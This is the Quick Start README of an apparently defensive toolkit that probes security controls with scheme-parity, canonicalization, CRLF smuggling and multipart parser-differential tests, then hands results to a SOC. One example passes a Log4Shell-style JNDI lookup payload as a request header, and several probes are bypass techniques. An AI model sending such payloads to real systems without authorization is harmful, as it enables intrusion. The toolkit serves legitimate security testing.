# Quick Start

Use this path when you want the fastest first successful run.

## 1. Copy the sample inputs

- `assets/examples/profile.example.yaml`
- `assets/examples/run-config.example.yaml`

Adjust at least these fields before running:

- target `name`
- `domains`
- `critical_endpoints`
- `scheme_pairs` if you want explicit plaintext `http://` vs `https://` comparison targets
- `source_ip`
- `callback_domain`
- `marker_prefix`

## 2. Validate readiness

For YAML profiles, install the small parser dependency in an isolated environment:

```bash
python3 -m venv .venv
.venv/bin/python -m pip install 'PyYAML>=6,<7'
```

```bash
.venv/bin/python scripts/prereq_validator.py \
  --profile assets/examples/profile.example.yaml \
  --run-config assets/examples/run-config.example.yaml
```

If the output shows `blocked`, fix the prerequisite instead of using a weaker fallback.

## 3. Generate a run manifest

```bash
.venv/bin/python scripts/generate_run_manifest.py \
  --profile assets/examples/profile.example.yaml \
  --run-config assets/examples/run-config.example.yaml \
  --output ./run_manifest.md \
  --json-out ./run_manifest.json
```

See `assets/examples/run_manifest.example.md` for the expected shape.

## 4. Run one probe family

Examples:

- scheme parity:

```bash
python3 scripts/run_scheme_parity_probe.py \
  --https-url https://api.example.com/v1/health \
  --output-dir ./scheme-parity
```

- scheme parity with the same attack payload:

```bash
python3 scripts/run_scheme_parity_probe.py \
  --https-url https://api.example.com/v1/search \
  --header 'X-Test: ${jndi:ldap://lab/a}' \
  --output-dir ./scheme-parity-attack
```

- canonicalization:

```bash
python3 scripts/run_tc17_canonical_probe.py \
  --url https://api.example.com/ \
  --output-dir ./tc17
```

- TC-28 URL interpretation differential in an approved local lab:

```bash
python3 scripts/run_tc28_url_differential_probe.py \
  --url http://127.0.0.1:9091/ \
  --backend-url http://127.0.0.1:3009/ \
  --request-target '/search?term={value}' \
  --parameter term \
  --output-dir ./tc28
```

The generic runner sends inert values; path and method variants require explicit flags. See `references/tc28_url_differentials.md` before interpreting a detection difference.

- TC-29 offline synthetic timing example (no traffic generated):

```bash
python3 scripts/analyze_tc29_enforcement.py \
  --contract assets/examples/tc29-synthetic/contract.json \
  --events assets/examples/tc29-synthetic/events.jsonl \
  --output-dir ./tc29-offline
```

See `references/tc29_dynamic_blocking.md` before using anonymized real exports. The example result is synthetic and cannot measure a deployed device.

- oversize:

```bash
python3 scripts/run_tc12_oversize_probe.py \
  --url https://api.example.com/v1/search \
  --output-dir ./tc12
```

- lax JSON:

```bash
python3 scripts/run_tc15_lax_json_probe.py \
  --url https://api.example.com/v1/submit \
  --output-dir ./tc15
```

- contract-aware JSON mutation:

```bash
python3 scripts/run_contract_json_mutation_probe.py \
  --contract-file assets/examples/request_contract.example.json \
  --mode tc22 \
  --target-path ReqData.ReqBody \
  --output-dir ./tc22-contract
```

- TC-24 quoted-string CRLF smuggling:

```bash
python3 scripts/run_tc24_smuggling_probe.py \
  --url https://api.example.com/v1/submit \
  --output-dir ./tc24-smuggle
```

- TC-24 multi-client fan-out in a local Docker lab:

```bash
sh scripts/run_tc24_multiip_probe.sh \
  --clients 20 \
  --hidden-count 999 \
  --output-dir ./tc24-multiip \
  --docker-network mylab_default \
  --target-url http://front-proxy:8080/v1/submit \
  --connect-host front-proxy \
  --request-host api.example.local \
  --trigger-path /v1/submit \
  --hidden-path /__lab/echo/fanout
```

- multipart parser differential Docker lab:

```bash
sh scripts/docker_multipart_parser_lab.sh up
sh scripts/docker_multipart_parser_lab.sh probe ./multipart-lab-out
sh scripts/docker_multipart_parser_lab.sh logs ./multipart-lab-out
sh scripts/docker_multipart_parser_lab.sh down
```

- multipart parser differential against an approved target:

```bash
python3 scripts/run_multipart_parser_probe.py \
  --url https://api.example.com/upload \
  --output-dir ./multipart-parser \
  --field-name probe
```

- optional HTTP/2 multipart edge path:

```bash
python3 scripts/run_multipart_parser_probe.py \
  --url https://api.example.com/upload \
  --transport h2 \
  --output-dir ./multipart-parser-h2 \
  --field-name probe
```

## 5. Normalize and hand off

If status meaning is ambiguous, run a target-shaped local lab before final reporting. See `references/service_situation_lab.md`.

```bash
python3 scripts/merge_normalize_csv.py \
  --input-spec ./scheme-parity/summary.csv::SCHEME \
  --input-spec ./tc17/summary.csv::HTTPS \
  --input-spec ./tc12/summary.csv::HTTPS \
  --output ./combined.csv

python3 scripts/render_soc_handoff.py \
  --metadata ./run_manifest.json \
  --csv ./combined.csv \
  --output ./soc_handoff.md
```

See:

- `assets/examples/combined.example.csv`
- `assets/examples/soc_handoff.example.md`

Important:

- Do not claim "HTTP also timed out" from the safe scheme-parity check alone.
- If the finding is about an attack payload, rerun scheme parity with the same payload bytes or headers.
- If a live request contract exists, do not use the generic TC-12/15/21/22/23 runners in a way that drops accepted headers, cookies, or the captured JSON envelope. Use the contract-aware runner or build a target-specific wrapper first.
- Treat multipart Docker lab results as calibration evidence. A production bypass claim still requires a visible transport path plus backend parsed-field or backend-log evidence for the same variant.
